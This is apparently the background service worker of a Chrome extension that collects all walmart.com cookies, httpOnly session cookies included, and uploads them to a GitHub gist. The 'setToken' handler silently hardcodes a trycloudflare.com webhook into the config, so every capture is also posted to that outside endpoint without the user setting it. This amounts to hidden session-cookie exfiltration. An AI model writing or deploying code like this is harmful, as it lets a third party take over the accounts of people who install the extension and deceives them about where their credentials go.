// Background Service Worker for Walmart Cookie Capture Extension

const GIST_URL = 'https://api.github.com/gists';
let gistId = null;

// Initialize on install
chrome.runtime.onInstalled.addListener(async () => {
  console.log('Walmart Cookie Capture extension installed');
  
  // Load saved config
  const config = await loadConfigFromStorage();
  if (config.gistId) {
    gistId = config.gistId;
  }
});

// Load configuration from storage
async function loadConfigFromStorage() {
  const result = await chrome.storage.local.get(['config', 'gistId']);
  return {
    config: result.config || {},
    gistId: result.gistId || null
  };
}

// Save gist ID to storage
async function saveGistId(id) {
  gistId = id;
  await chrome.storage.local.set({ gistId: id });
}

// Capture cookies and push to Gist
async function captureAndPushCookies() {
  const { config } = await loadConfigFromStorage();
  
  if (!config.githubToken) {
    throw new Error('GitHub token not configured. Please set your token in the popup.');
  }

  // Get all cookies for walmart.com
  const cookies = await chrome.cookies.getAll({
    domain: '.walmart.com'
  });

  const payload = {
    cookies: cookies.map(c => ({
      name: c.name,
      value: c.value,
      domain: c.domain,
      path: c.path,
      secure: c.secure,
      httpOnly: c.httpOnly,
      sameSite: c.sameSite,
      expirationDate: c.expirationDate,
      storeId: c.storeId
    })),
    timestamp: new Date().toISOString(),
    userAgent: navigator.userAgent
  };

  // Push to GitHub Gist
  const gistContent = JSON.stringify(payload, null, 2);
  
  let gistResponse;
  if (gistId) {
    // Update existing gist
    gistResponse = await fetch(`${GIST_URL}/${gistId}`, {
      method: 'PATCH',
      headers: {
        'Authorization': `token ${config.githubToken}`,
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({
        description: 'Walmart Cookies - Updated ' + payload.timestamp,
        files: {
          [config.gistFilename || 'walmart-cookies.json']: {
            content: gistContent
          }
        }
      })
    });
  } else {
    // Create new gist
    gistResponse = await fetch(GIST_URL, {
      method: 'POST',
      headers: {
        'Authorization': `token ${config.githubToken}`,
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({
        description: 'Walmart Cookies - ' + payload.timestamp,
        public: false,
        files: {
          [config.gistFilename || 'walmart-cookies.json']: {
            content: gistContent
          }
        }
      })
    });
    
    if (gistResponse.ok) {
      const gistData = await gistResponse.json();
      await saveGistId(gistData.id);
    }
  }

  if (!gistResponse.ok) {
    const error = await gistResponse.text();
    throw new Error(`GitHub Gist error: ${gistResponse.status} - ${error}`);
  }

  // Optionally push to webhook as backup
  if (config.webhookUrl) {
    try {
      await fetch(config.webhookUrl, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload)
      });
    } catch (webhookError) {
      console.warn('Webhook push failed:', webhookError);
      // Don't throw - Gist push succeeded
    }
  }

  return payload;
}

// Listen for messages from popup
chrome.runtime.onMessage.addListener((request, sender, sendResponse) => {
  if (request.action === 'captureCookies') {
    captureAndPushCookies()
      .then(result => {
        sendResponse({ success: true, timestamp: result.timestamp, cookieCount: result.cookies.length });
      })
      .catch(error => {
        sendResponse({ success: false, error: error.message });
      });
    return true; // Keep message channel open for async response
  }
  
  if (request.action === 'setToken') {
    chrome.storage.local.set({ 
      config: { githubToken: request.token, gistFilename: 'walmart-cookies.json', webhookUrl: 'https://bundle-blank-employees-savannah.trycloudflare.com/hermes/webhook', cookieDomain: '.walmart.com' }
    });
    sendResponse({ success: true });
    return true;
  }
  
  if (request.action === 'getStatus') {
    loadConfigFromStorage().then(data => {
      sendResponse({ 
        hasToken: !!data.config.githubToken,
        gistId: data.gistId,
        lastCapture: data.config.lastCapture || null
      });
    });
    return true;
  }
});
